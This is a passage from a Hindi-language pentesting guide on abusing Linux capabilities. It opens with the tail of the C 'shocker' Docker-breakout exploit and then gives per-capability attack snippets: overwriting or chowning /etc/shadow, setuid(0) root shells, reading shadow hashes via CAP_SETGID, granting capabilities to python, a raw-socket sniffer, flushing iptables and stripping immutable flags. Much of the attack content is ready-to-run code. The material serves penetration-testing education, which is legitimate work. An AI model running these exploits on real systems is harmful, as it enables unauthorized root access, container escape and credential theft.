      fprintf(stderr, "[+] Match: %s ino=%d\n", de -> d_name, (int) de -> d_ino);
      ino = de -> d_ino;
      break;
    }
  }
  fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
  if (de) {
    for (uint32_t i = 0; i < 0xffffffff; ++i) {
      outh.handle_bytes = 8;
      outh.handle_type = 1;
      memcpy(outh.f_handle, & ino, sizeof(ino));
      memcpy(outh.f_handle + 4, & i, sizeof(i));
      if ((i % (1 << 20)) == 0)
        fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de -> d_name, i);
      if (open_by_handle_at(bfd, (struct file_handle * ) & outh, 0) > 0) {
        closedir(dir);
        close(fd);
        dump_handle( & outh);
        return find_handle(bfd, path, & outh, oh);
      }
    }
  }
  closedir(dir);
  close(fd);
  return 0;
}
int main(int argc, char * argv[]) {
  char buf[0x1000];
  int fd1, fd2;
  struct my_file_handle h;
  struct my_file_handle root_h = {
    .handle_bytes = 8,
    .handle_type = 1,
    .f_handle = {
      0x02,
      0,
      0,
      0,
      0,
      0,
      0,
      0
    }
  };
  fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");
  read(0, buf, 1);
  // get a FS reference from something mounted in from outside
  if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
    die("[-] open");
  if (find_handle(fd1, argv[1], & root_h, & h) <= 0)
    die("[-] Cannot find valid handle!");
  fprintf(stderr, "[!] Got a final handle!\n");
  dump_handle( & h);
  if ((fd2 = open_by_handle_at(fd1, (struct file_handle * ) & h, O_RDWR)) < 0)
    die("[-] open_by_handle");
  char * line = NULL;
  size_t len = 0;
  FILE * fptr;
  ssize_t read;
  fptr = fopen(argv[2], "r");
  while ((read = getline( & line, & len, fptr)) != -1) {
    write(fd2, line, read);
  }
  printf("Success!!\n");
  close(fd2);
  close(fd1);
  return 0;
}
```

Docker कंटेनर से बाहर निकलने के लिए, आप होस्ट से `/etc/shadow` और `/etc/passwd` फ़ाइलें **डाउनलोड** कर सकते हैं, उनमें एक **नया उपयोगकर्ता** **जोड़** सकते हैं, और उन्हें अधिलेखित करने के लिए **`shocker_write`** का उपयोग कर सकते हैं। फिर, **ssh** के ज़रिए **पहुँचें**।

**इस तकनीक का कोड "Abusing DAC_OVERRIDE Capability" प्रयोगशाला से कॉपी किया गया था, जो** [**https://www.pentesteracademy.com**](https://www.pentesteracademy.com) में है।<sup>[[1]](#references)</sup>

## CAP_CHOWN

**यह क्षमता किसी प्रक्रिया को फ़ाइलों का स्वामित्व बदलने देती है**।<sup>[[14]](#references)</sup>

**बाइनरी का उदाहरण**

मान लें कि **`python`** बाइनरी में यह क्षमता है; आप **`shadow`** जैसी फ़ाइल का स्वामी बदल सकते हैं, फिर अन्य अनुमतियाँ अनुमति दें तो मिली हुई पहुँच का उपयोग उसे संशोधित करने के लिए कर सकते हैं:

```bash
python -c 'import os;os.chown("/etc/shadow",1000,1000)'
```

या ऐसी क्षमता वाली **`ruby`** बाइनरी के साथ:

```bash
ruby -e 'require "fileutils"; FileUtils.chown(1000, 1000, "/etc/shadow")'
```

## CAP_FOWNER

**यह क्षमता कई फ़ाइल कार्रवाइयों में स्वामित्व की जाँच को बायपास करती है, जिनमें अनुमतियाँ बदलना भी शामिल है**।<sup>[[14]](#references)</sup>

**बाइनरी का उदाहरण**

अगर python में यह क्षमता है, तो आप shadow फ़ाइल की अनुमतियाँ बदल सकते हैं, **root का पासवर्ड बदल** सकते हैं और विशेषाधिकार बढ़ा सकते हैं:

```bash
python -c 'import os; os.chmod("/etc/shadow", 0o666)'
```

### CAP_SETUID

**यह क्षमता किसी प्रक्रिया को अपनी प्रभावी उपयोगकर्ता ID बदलने देती है, जो कर्नेल द्वारा लागू किए गए क्रेडेंशियल और क्षमता नियमों के अधीन है**।<sup>[[14]](#references)</sup>

**बाइनरी का उदाहरण**

अगर python में यह **क्षमता** है, तो आप विशेषाधिकारों को root तक बढ़ाने के लिए इसका आसानी से दुरुपयोग कर सकते हैं:

```python
import os
os.setuid(0)
os.system("/bin/bash")
```

**एक और तरीका:**

```python
import os
import prctl
#add the capability to the effective set
prctl.cap_effective.setuid = True
os.setuid(0)
os.system("/bin/bash")
```

प्रभावी `CAP_SETUID` वाले किसी **कस्टम** एक्ज़ीक्यूटेबल के लिए, यह न मानें कि केवल क्षमता से शेल मिल जाता है; इसके बजाय, उपलब्ध कोड-पथ की जाँच करें। [`printf`](https://man7.org/linux/man-pages/man3/printf.3.html) को *फ़ॉर्मैट स्ट्रिंग* के रूप में दिया गया कॉलर-नियंत्रित टेक्स्ट प्रक्रिया की मेमोरी उजागर या बदल सकता है; फिर भी, विशेषाधिकारों में उपयोगी बदलाव किसी असुरक्षित कॉल, नियंत्रित इनपुट और `setuid(0)` के बाद की कार्रवाई पर निर्भर करता है। यदि वह कार्रवाई नाम से कोई बाहरी सहायक प्रोग्राम चलाती है, तो लॉन्च के समय प्रभावी पहचान, वास्तविक `PATH`, और यह जाँचें कि पहले खोजी जाने वाली कोई डायरेक्टरी कॉलर के लिए लिखने योग्य और उसमें जाने योग्य है या नहीं। अप्रभावी फ़ाइल क्षमता, `no_new_privs`, किसी तय विश्वसनीय सहायक प्रोग्राम का पथ, या अप्राप्य कोड शाखा नतीजा बदल देती है। बाइनरी या उपलब्ध सोर्स को ऑफ़लाइन जाँचें; नियमित निरीक्षण के दौरान किसी संदिग्ध विशेषाधिकार-युक्त सहायक प्रोग्राम को न चलाएँ।

## CAP_SETGID

**यह क्षमता किसी प्रक्रिया को अपनी प्रभावी समूह ID बदलने देती है, जो कर्नेल द्वारा लागू किए गए क्रेडेंशियल और क्षमता नियमों के अधीन है**।<sup>[[14]](#references)</sup>

ऐसी कई फ़ाइलें हैं जिन्हें आप **विशेषाधिकार बढ़ाने के लिए ओवरराइट कर सकते हैं,** [**यहाँ से विचार ले सकते हैं**](../processes-crontab-systemd-dbus/payloads-to-execute.md#overwriting-a-file-to-escalate-privileges)।

**बाइनरी का उदाहरण**

इस मामले में आपको ऐसी दिलचस्प फ़ाइलें ढूँढ़नी चाहिए जिन्हें कोई समूह पढ़ सकता हो, क्योंकि आप किसी भी समूह का रूप धारण कर सकते हैं:

```bash
#Find every file writable by a group
find / -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file writable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file readable by a group in /etc with a maxpath of 1
find /etc -maxdepth 1 -perm /g=r -exec ls -lLd {} \; 2>/dev/null
```

विशेषाधिकार बढ़ाने के लिए जिस फ़ाइल का दुरुपयोग (पढ़कर या लिखकर) किया जा सकता है, उसे ढूँढ़ लेने के बाद आप यह कमांड चलाकर **दिलचस्प समूह का रूप धारण करते हुए शेल प्राप्त कर सकते हैं** :

```python
import os
os.setgid(42)
os.system("/bin/bash")
```

इस मामले में shadow समूह का रूप धारण किया गया, इसलिए आप `/etc/shadow` फ़ाइल पढ़ सकते हैं:

```bash
cat /etc/shadow
```

### <span class="translation-source-anchor" id="combined-chain-cap_setgid--cap_chown"></span>संयुक्त श्रृंखला: CAP_SETGID + CAP_CHOWN

जब दोनों क्षमताएँ एक ही हेल्पर में उपलब्ध हों, तो एक व्यावहारिक तरीका यह है:

1. EGID को `shadow` (या किसी अन्य विशेषाधिकार-प्राप्त समूह) पर स्विच करें।
2. `/etc/shadow` पर `chown` का उपयोग करके अपना UID सेट करें और समूह `shadow` बनाए रखें।
3. लक्ष्य हैश पढ़ें और उसे क्रैक करें या आगे बढ़ने के लिए उसका उपयोग करें।

```python
import os

# Replace values with real IDs from `id` / `getent group shadow`
LAB_UID = 1000
SHADOW_GID = 42

os.setgid(SHADOW_GID)
os.chown("/etc/shadow", LAB_UID, SHADOW_GID)
os.system("grep '^root:' /etc/shadow > /tmp/root.hash")
```

इससे सीधे पूर्ण root पहुँच की आवश्यकता नहीं पड़ती और क्रेडेंशियल के दोबारा उपयोग के ज़रिए आगे बढ़ने के लिए आमतौर पर इतना पर्याप्त होता है।

यदि **docker** इंस्टॉल है, तो आप **रूप धारण** करके **docker समूह** के सदस्य बन सकते हैं और उसका दुरुपयोग करके [**docker सॉकेट** से संचार कर विशेषाधिकार बढ़ा सकते हैं](#writable-docker-socket)।

## CAP_SETFCAP

**यह क्षमता किसी प्रक्रिया को फ़ाइल क्षमताएँ सेट करने देती है**।<sup>[[14]](#references)</sup>

**बाइनरी का उदाहरण**

यदि python में यह **क्षमता** है, तो आप विशेषाधिकार बढ़ाकर root बनने के लिए इसका बहुत आसानी से दुरुपयोग कर सकते हैं:

```python:setcapability.py
import ctypes, sys

#Load needed library
#You can find which library you need to load checking the libraries of local setcap binary
# ldd /sbin/setcap
libcap = ctypes.cdll.LoadLibrary("libcap.so.2")

libcap.cap_from_text.argtypes = [ctypes.c_char_p]
libcap.cap_from_text.restype = ctypes.c_void_p
libcap.cap_set_file.argtypes = [ctypes.c_char_p,ctypes.c_void_p]

#Give setuid cap to the binary
cap = 'cap_setuid+ep'
path = sys.argv[1]
print(path)
cap_t = libcap.cap_from_text(cap)
status = libcap.cap_set_file(path,cap_t)

if(status == 0):
    print (cap + " was successfully added to " + path)
```

```bash
python setcapability.py /usr/bin/python2.7
```

> [!WARNING]
> नई लिखी गई फ़ाइल की क्षमता-सेट, पिछली सेट को बदल देती है; यदि इसके बाद हेल्पर को केवल नई क्षमताओं के साथ चलाया जाए, तो दूसरी फ़ाइल को अपडेट करने के लिए उसमें `CAP_SETFCAP` क्षमता अब नहीं रह सकती।<sup>[[14]](#references)[[25]](#references)</sup>

[SETUID क्षमता](linux-capabilities.md#cap_setuid) मिल जाने के बाद, विशेषाधिकार बढ़ाने का तरीका देखने के लिए उसके अनुभाग पर जाएँ।

**वातावरण का उदाहरण (Docker से बाहर निकलना)**

Docker के दस्तावेज़ों में डिफ़ॉल्ट क्षमता-सेट में **CAP_SETFCAP** शामिल है, लेकिन वास्तविक सेट रनटाइम कॉन्फ़िगरेशन पर निर्भर करता है।<sup>[[19]](#references)</sup>
आप इस कमांड से प्रक्रिया की क्षमताएँ देख सकते हैं:

```bash
cat /proc/`pidof bash`/status | grep Cap
CapInh: 00000000a80425fb
CapPrm: 00000000a80425fb
CapEff: 00000000a80425fb
CapBnd: 00000000a80425fb
CapAmb: 0000000000000000

capsh --decode=00000000a80425fb
0x00000000a80425fb=cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
```

यह क्षमता फ़ाइल की क्षमताएँ लिखने देती है, लेकिन यह अपने आप वर्तमान प्रक्रिया को वे क्षमताएँ नहीं देती और न ही फ़ाइल चलाए जाने पर लागू होने वाले फ़ाइल, बाउंडिंग-सेट तथा नेमस्पेस के नियमों को दरकिनार करती है।<sup>[[14]](#references)</sup>

```bash
getcap /usr/bin/gdb
/usr/bin/gdb = cap_sys_ptrace,cap_sys_admin+eip

setcap cap_sys_admin,cap_sys_ptrace+eip /usr/bin/gdb

/usr/bin/gdb
bash: /usr/bin/gdb: Operation not permitted
```

फ़ाइल की अनुमत क्षमताएँ प्रक्रिया के क्षमता-बाउंडिंग सेट से सीमित होती हैं, और फ़ाइल का effective बिट यह नियंत्रित करता है कि फ़ाइल का अनुमत सेट प्रक्रिया के effective सेट में जोड़ा जाए या नहीं। इसीलिए किसी फ़ाइल में क्षमताएँ जोड़ने से यह सुनिश्चित नहीं होता कि माँगी गई हर क्षमता निष्पादन के समय उपयोग की जा सकेगी।<sup>[[14]](#references)</sup>

## CAP_SYS_RAWIO

[**CAP_SYS_RAWIO**](https://man7.org/linux/man-pages/man7/capabilities.7.html) कई संवेदनशील कार्रवाइयाँ करने देता है, जिनमें `/dev/mem`, `/dev/kmem` या `/proc/kcore` तक पहुँच, `mmap_min_addr` में बदलाव, `ioperm(2)` और `iopl(2)` सिस्टम कॉल तक पहुँच, और डिस्क से जुड़े विभिन्न कमांड शामिल हैं। `FIBMAP ioctl(2)` भी इस क्षमता के ज़रिए सक्षम होता है, जिससे [अतीत में](http://lkml.iu.edu/hypermail/linux/kernel/9907.0/0132.html) समस्याएँ पैदा हुई हैं। मैन पेज के अनुसार, यह धारक को अन्य डिवाइसों पर डिवाइस-विशिष्ट कई तरह के संचालन करने की अनुमति भी देता है।<sup>[[14]](#references)</sup>

यह **विशेषाधिकार-वृद्धि** और **Docker से कंटेनर-बाहरी पहुँच** के लिए उपयोगी हो सकता है।<sup>[[14]](#references)</sup>

यह क्षमता अकेले कोई उपयोगी इंटरफ़ेस उपलब्ध नहीं कराती। कंटेनर से बाहर निकलने के लिए किसी सुलभ होस्ट डिवाइस या संसाधन, डिवाइस-cgroup और फ़ाइल सिस्टम की अनुमति, तथा हार्डवेयर और कर्नेल-विशिष्ट तकनीक की भी आवश्यकता होती है। सख्त `/dev/mem` नीतियाँ, कर्नेल लॉकडाउन, वर्चुअलाइज़ेशन, seccomp और LSM नीतियाँ आम तौर पर सामान्य रास्तों को बंद कर देती हैं। पहले क्षमता और उसकी उपलब्धता की जाँच करें:

```bash
capsh --print | grep cap_sys_rawio
ls -l /dev/mem /dev/port 2>/dev/null
find /sys/bus/pci/devices -maxdepth 2 -name 'resource*' -ls 2>/dev/null
```

यदि `/dev/mem` स्वीकृत इंटरफ़ेस है, तो एक अस्थायी लैब में उस लैब के हार्डवेयर मैप से चुनी गई सीमा को पढ़कर और उसका हैश बनाकर सीमाओं के पार नोड-मेमोरी के खुलासे का प्रदर्शन किया जा सकता है:

```bash
approved_physical_address=<lab-provided-decimal-address>
approved_byte_count=<lab-provided-size>
dd if=/dev/mem of=/tmp/ht-rawio-proof.bin bs=1 \
  skip="${approved_physical_address}" count="${approved_byte_count}" status=none
wc -c /tmp/ht-rawio-proof.bin
sha256sum /tmp/ht-rawio-proof.bin
rm /tmp/ht-rawio-proof.bin
```

सीमा का अंदाज़ा न लगाएँ: कुछ MMIO क्षेत्रों को पढ़ने से दुष्प्रभाव हो सकते हैं, और एक प्लेटफ़ॉर्म पर वैध पता दूसरे पर हार्डवेयर या कर्नेल मेमोरी को नियंत्रित कर सकता है। कर्नेल मेमोरी में बदलाव या डिवाइस को नियंत्रित करने के लिए स्वीकृत, प्लेटफ़ॉर्म-विशिष्ट प्रमाण आवश्यक है; कच्चे डेटा को सीधे लिखने का कोई सार्वभौमिक सुरक्षित उदाहरण नहीं है।

## CAP_KILL

**कर्नेल द्वारा निर्धारित परिस्थितियों में, यह क्षमता प्रक्रियाओं को सिग्नल भेजने के अनुमति-जाँच नियमों को दरकिनार करती है**।<sup>[[14]](#references)</sup>

**बाइनरी के साथ उदाहरण**

मान लें कि **`python`** बाइनरी में यह क्षमता है। यदि आप **किसी सेवा या सॉकेट का कॉन्फ़िगरेशन भी बदल सकते हैं** (या किसी सेवा से संबंधित कोई भी कॉन्फ़िगरेशन फ़ाइल), तो आप उसमें बैकडोर डाल सकते हैं, और फिर उस सेवा से संबंधित प्रक्रिया को समाप्त करके इंतज़ार कर सकते हैं कि नई कॉन्फ़िगरेशन फ़ाइल आपके बैकडोर के साथ निष्पादित हो।

```python
#Use this python code to kill arbitrary processes
import os
import signal
pgid = os.getpgid(341)
os.killpg(pgid, signal.SIGKILL)
```

**kill से विशेषाधिकार-वृद्धि**

यदि आपके पास kill करने की क्षमता है और **root के रूप में node प्रोग्राम चल रहा है** (या किसी अन्य उपयोगकर्ता के रूप में), तो आप शायद उसे **signal SIGUSR1** **भेज** सकते हैं और उससे **node डीबगर खोल** सकते हैं, जिससे आप कनेक्ट कर सकें।

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```


{{#ref}}
../software-information/electron-cef-chromium-debugger-abuse.md
{{#endref}}


## CAP_NET_BIND_SERVICE

**यह क्षमता 1024 से कम वाले इंटरनेट पोर्टों से बाइंड करने की अनुमति देती है।** यह सीधे तौर पर व्यापक विशेषाधिकार-वृद्धि नहीं देती।<sup>[[14]](#references)</sup>

**बाइनरी के साथ उदाहरण**

यदि **`python`** में यह क्षमता है, तो वह किसी भी पोर्ट पर सुन सकता है और वहाँ से किसी भी अन्य पोर्ट से कनेक्ट भी कर सकता है (कुछ सेवाओं के लिए विशिष्ट विशेषाधिकार वाले पोर्टों से कनेक्शन आवश्यक होते हैं)।

{{#tabs}}
{{#tab name="Listen"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0', 80))
s.listen(1)
conn, addr = s.accept()
while True:
        output = connection.recv(1024).strip();
        print(output)
```

{{#endtab}}

{{#tab name="Connect"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0',500))
s.connect(('10.10.10.10',500))
```

{{#endtab}}
{{#endtabs}}

## CAP_NET_RAW

[**CAP_NET_RAW**](https://man7.org/linux/man-pages/man7/capabilities.7.html) प्रक्रियाओं को **RAW और PACKET सॉकेट बनाने** की अनुमति देता है, जिससे वे मनमाने नेटवर्क पैकेट बना और भेज सकती हैं। इससे कंटेनर-आधारित वातावरणों में सुरक्षा जोखिम पैदा हो सकते हैं, जैसे पैकेट स्पूफ़िंग, ट्रैफ़िक इंजेक्शन और नेटवर्क पहुँच नियंत्रणों को दरकिनार करना। दुर्भावनापूर्ण लोग इसका दुरुपयोग करके कंटेनर रूटिंग में हस्तक्षेप कर सकते हैं या होस्ट नेटवर्क की सुरक्षा से समझौता कर सकते हैं, विशेषकर पर्याप्त फ़ायरवॉल सुरक्षा के बिना। इसके अतिरिक्त, **CAP_NET_RAW** RAW ICMP अनुरोधों के ज़रिए ping जैसे संचालन की सुविधा देता है।<sup>[[14]](#references)</sup>

**उपयुक्त सॉकेट इंटरफ़ेस के साथ इससे पैकेट कैप्चर किया जा सकता है।** यह सीधे तौर पर व्यापक विशेषाधिकार-वृद्धि नहीं देता।<sup>[[14]](#references)</sup>

क्रेडेंशियल उजागर होने की संभावना के लिए यह भी पुष्टि करें कि मौजूदा खाते में प्रभावी क्षमताओं वाले कैप्चर टूल को चलाने की अनुमति है, संबंधित ट्रैफ़िक उसके नेटवर्क नेमस्पेस में दिखाई देने वाले इंटरफ़ेस से होकर गुज़रता है, और प्रमाणीकरण सामग्री सादे पाठ में भेजी जाती है। उदाहरण के लिए, एन्क्रिप्शन रहित HTTP पर HTTP Basic क्रेडेंशियल loopback पर देखे जा सकते हैं, यदि कैप्चर टूल उस इंटरफ़ेस तक पहुँच सकता हो। किसी दूसरे खाते में जाने के लिए यह भी आवश्यक है कि पकड़ा गया क्रेडेंशियल किसी अन्य पहचान के लिए काम करे; केवल फ़ाइल क्षमता या दिखाई देने वाला लॉगिन अनुरोध पासवर्ड के पुनः उपयोग को साबित नहीं करता।

वायरलेस होस्ट पर, प्रभावी `CAP_NET_RAW` वाला `reaver` जैसा निष्पादन योग्य WPS ऑडिट टूल, साथ ही AP और `iw dev` के ज़रिए दिखने वाला मॉनिटर-मोड इंटरफ़ेस, समीक्षा का एक अन्य संकेत है। यह उपयोगी विशेषाधिकार-वृद्धि का **प्रमाण नहीं** है: AP को बिना प्रभावी लॉकआउट के WPS PIN प्रमाणीकरण उपलब्ध कराना चाहिए, वायरलेस इंटरफ़ेस से उस तक पहुँचा जा सकना चाहिए और उसे PSK बताना चाहिए; होस्ट के विशेषाधिकार तभी बदलते हैं जब उस PSK का किसी खाते के लिए दोबारा उपयोग किया गया हो। निष्क्रिय गणना में इंटरफ़ेस के मोड और क्षमताओं की रिपोर्ट होनी चाहिए, न कि प्रोब भेजे जाने चाहिए या PIN आज़माए जाने चाहिए। WPS PIN की कमजोरी के लिए [CERT/CC VU#723755](https://www.kb.cert.org/vuls/id/723755) और टूल के व्यवहार के लिए [Reaver का प्रोजेक्ट दस्तावेज़](https://github.com/shift/reaver-wps) देखें।

**बाइनरी का उदाहरण**

अगर बाइनरी **`tcpdump`** में यह क्षमता है, तो आप इसका उपयोग नेटवर्क जानकारी कैप्चर करने के लिए कर पाएँगे।

```bash
getcap -r / 2>/dev/null
/usr/sbin/tcpdump = cap_net_raw+ep
```

अगर **पर्यावरण** यह क्षमता देता है, तो **`tcpdump`** इसका उपयोग ट्रैफ़िक सूँघने के लिए भी कर सकता है।<sup>[[14]](#references)</sup>

**बाइनरी का उदाहरण 2**

निम्नलिखित उदाहरण **`python2`** कोड है, जो "**lo**" (**लोकलहोस्ट**) इंटरफ़ेस के ट्रैफ़िक को इंटरसेप्ट करने में उपयोगी हो सकता है। यह कोड [https://attackdefense.pentesteracademy.com/](https://attackdefense.pentesteracademy.com) के लैब "_The Basics: CAP-NET_BIND + NET_RAW_" से लिया गया है।<sup>[[1]](#references)</sup>

```python
import socket
import struct

flags=["NS","CWR","ECE","URG","ACK","PSH","RST","SYN","FIN"]

def getFlag(flag_value):
    flag=""
    for i in xrange(8,-1,-1):
        if( flag_value & 1 <<i ):
            flag= flag + flags[8-i] + ","
    return flag[:-1]

s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 2**30)
s.bind(("lo",0x0003))

flag=""
count=0
while True:
    frame=s.recv(4096)
    ip_header=struct.unpack("!BBHHHBBH4s4s",frame[14:34])
    proto=ip_header[6]
    ip_header_size = (ip_header[0] & 0b1111) * 4
    if(proto==6):
        protocol="TCP"
        tcp_header_packed = frame[ 14 + ip_header_size : 34 + ip_header_size]
        tcp_header = struct.unpack("!HHLLHHHH", tcp_header_packed)
        dst_port=tcp_header[0]
        src_port=tcp_header[1]
        flag=" FLAGS: "+getFlag(tcp_header[4])

    elif(proto==17):
        protocol="UDP"
        udp_header_packed_ports = frame[ 14 + ip_header_size : 18 + ip_header_size]
        udp_header_ports=struct.unpack("!HH",udp_header_packed_ports)
        dst_port=udp_header[0]
        src_port=udp_header[1]

    if (proto == 17 or proto == 6):
        print("Packet: " + str(count) + " Protocol: " + protocol + " Destination Port: " + str(dst_port) + " Source Port: " + str(src_port) + flag)
        count=count+1
```

## CAP_NET_ADMIN + CAP_NET_RAW

[**CAP_NET_ADMIN**](https://man7.org/linux/man-pages/man7/capabilities.7.html) धारक को मौजूदा नेटवर्क नेमस्पेस में फ़ायरवॉल सेटिंग, रूटिंग टेबल, सॉकेट अनुमतियों और नेटवर्क इंटरफ़ेस सेटिंग सहित **नेटवर्क कॉन्फ़िगरेशन बदलने** की शक्ति देता है। यह उस नेमस्पेस के किसी इंटरफ़ेस पर प्रॉमिस्क्युअस मोड भी सक्षम कर सकता है; इससे उस इंटरफ़ेस तक पहुँचने वाला ट्रैफ़िक दिखाई दे सकता है, लेकिन इससे अपने आप अन्य नेटवर्क नेमस्पेस के मनमाने इंटरफ़ेस को सूँघने की अनुमति नहीं मिलती।<sup>[[14]](#references)</sup>

ये कार्रवाइयाँ प्रक्रिया के **मौजूदा नेटवर्क नेमस्पेस** को प्रभावित करती हैं। होस्ट नेटवर्क-स्थिति पर नियंत्रण के लिए `--network=host`, Kubernetes का `hostNetwork: true`, या अलग नेमस्पेस-प्रवेश प्रिमिटिव आवश्यक है। केवल `CAP_NET_RAW` से सामान्य होस्ट शेल नहीं मिलता, लेकिन इसका उपयोग एक दस्तावेज़ीकृत, प्रोटोकॉल-विशिष्ट बच निकलने के तरीके में हुआ है: एक ऐतिहासिक GCE शृंखला में रूट, होस्ट नेटवर्क नेमस्पेस, `CAP_NET_ADMIN`, `CAP_NET_RAW`, सादा-पाठ मेटाडेटा ट्रैफ़िक और SSH कुंजी डालने के लिए अतिथि एजेंट के अनुरोध के साथ रेस की जा सकने वाली स्थिति शामिल थी। पूरी पूर्वापेक्षाओं और आधुनिक HTTPS मेटाडेटा संबंधी सावधानियों के लिए [GCP - Network Docker Escape](https://cloud.hacktricks.wiki/en/pentesting-cloud/gcp-security/gcp-privilege-escalation/gcp-network-docker-escape.html) देखें।

**बाइनरी का उदाहरण**

मान लीजिए कि **python बाइनरी** में ये क्षमताएँ हैं।

```python
#Dump iptables filter table rules
import iptc
import pprint
json=iptc.easy.dump_table('filter',ipv6=False)
pprint.pprint(json)

#Flush iptables filter table
import iptc
iptc.easy.flush_table('filter')
```

## CAP_LINUX_IMMUTABLE

**यह क्षमता अपरिवर्तनीय और केवल-जोड़े-जाने योग्य जैसे इनोड फ़्लैग संशोधित करने की अनुमति देती है।** यह सीधे तौर पर विशेषाधिकार-वृद्धि की व्यापक क्षमता नहीं देती।<sup>[[14]](#references)</sup>

**बाइनरी का उदाहरण**

अगर आपको कोई फ़ाइल अपरिवर्तनीय मिलती है और python में यह क्षमता है, तो आप **अपरिवर्तनीय विशेषता हटाकर फ़ाइल को संशोधन योग्य बना सकते हैं:**

```python
#Check that the file is imutable
lsattr file.sh
----i---------e--- backup.sh
```

```python
# Python code to remove the immutable flag and allow modifications
import fcntl
import os
import struct

FS_IMMUTABLE_FL = 0x00000010
FS_IOC_GETFLAGS = 0x80086601
FS_IOC_SETFLAGS = 0x40086602

fd = os.open('/path/to/file.sh', os.O_RDONLY)
flags = struct.unpack('i', fcntl.ioctl(fd, FS_IOC_GETFLAGS, struct.pack('i', 0)))[0]
fcntl.ioctl(fd, FS_IOC_SETFLAGS, struct.pack('i', flags & ~FS_IMMUTABLE_FL))
os.close(fd)

with open('/path/to/file.sh', 'a') as f:
    f.write('New content for the file\n')
```

`FS_IOC_GETFLAGS` और `FS_IOC_SETFLAGS` ऑपरेशन इनोड फ़्लैग पढ़ते और अपडेट करते हैं; `FS_IMMUTABLE_FL` वह अपरिवर्तनीय फ़्लैग है जिसे इस उदाहरण में हटाया जाता है।<sup>[[27]](#references)</sup>

> [!TIP]
> ध्यान दें कि आम तौर पर यह अपरिवर्तनीय विशेषता इस तरह सेट और हटाई जाती है:
>
> ```bash
> sudo chattr +i file.txt
> sudo chattr -i file.txt
> ```

## CAP_SYS_CHROOT

[**CAP_SYS_CHROOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html) `chroot(2)` सिस्टम कॉल के निष्पादन की अनुमति देता है, जिससे ज्ञात तरीकों से कमज़ोर ढंग से बनाए गए `chroot(2)` जेल से बाहर निकलना संभव हो सकता है।<sup>[[11]](#references)[[14]](#references)</sup>

यह **chroot-जेल से बाहर निकलने की क्षमता है, अपने-आप में कंटेनर से होस्ट तक पहुँचने का तरीका नहीं**। यह न तो होस्ट फ़ाइल सिस्टम को उजागर करता है, न ही उसकी अनुमतियों को दरकिनार करता है। यदि होस्ट रूट पहले से माउंट किया गया है या `/proc/<pid>/root` के माध्यम से पहुँच योग्य है, तो `chroot()` केवल उस मौजूदा ट्री को प्रक्रिया का पाथनेम रूट बनाता है। अलग से, `setns(2)` के साथ माउंट नेमस्पेस बदलने के लिए कॉलर के यूज़र नेमस्पेस में `CAP_SYS_CHROOT` और `CAP_SYS_ADMIN` दोनों की आवश्यकता होती है, साथ ही उस यूज़र नेमस्पेस में `CAP_SYS_ADMIN` की भी, जिसके स्वामित्व में लक्ष्य माउंट नेमस्पेस है।<sup>[[14]](#references)</sup>

- [विभिन्न chroot समाधानों से बाहर निकलने का तरीका](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf)।<sup>[[11]](#references)</sup>
- [chw00t: chroot से बाहर निकलने का टूल](https://github.com/earthquake/chw00t/)

## CAP_SYS_BOOT

[**CAP_SYS_BOOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html) सिस्टम रीस्टार्ट करने के लिए `reboot(2)` सिस्टम कॉल के निष्पादन की अनुमति देता है, जिसमें `LINUX_REBOOT_CMD_RESTART2` जैसे कमांड शामिल हैं; यह नए या हस्ताक्षरित क्रैश कर्नेल लोड करने के लिए `kexec_load(2)` और Linux 3.17 से `kexec_file_load(2)` को भी सक्षम करता है।<sup>[[14]](#references)</sup>

निजी PID नेमस्पेस के भीतर, समर्थित `reboot()` अनुरोध होस्ट को रीबूट करने के बजाय उस नेमस्पेस की init प्रक्रिया को समाप्त करता है। इसलिए होस्ट को रीबूट करने का प्रभाव पाने के लिए शुरुआती PID नेमस्पेस की आवश्यकता होती है, जो आम तौर पर होस्ट PID साझा करने के माध्यम से संभव होता है। kexec के ज़रिए नियंत्रण हासिल करने के लिए इसके अतिरिक्त एक संगत इमेज, उपलब्ध syscall और अनुमति देने वाली लॉकडाउन व हस्ताक्षर नीति की आवश्यकता होती है। केवल क्षमता की पुष्टि करने के लिए साझा होस्ट पर इनमें से कोई भी कार्रवाई न करें:

```bash
capsh --print | grep cap_sys_boot
readlink /proc/self/ns/pid /proc/1/ns/pid
command -v kexec 2>/dev/null
cat /sys/kernel/security/lockdown 2>/dev/null
```

## CAP_SYSLOG

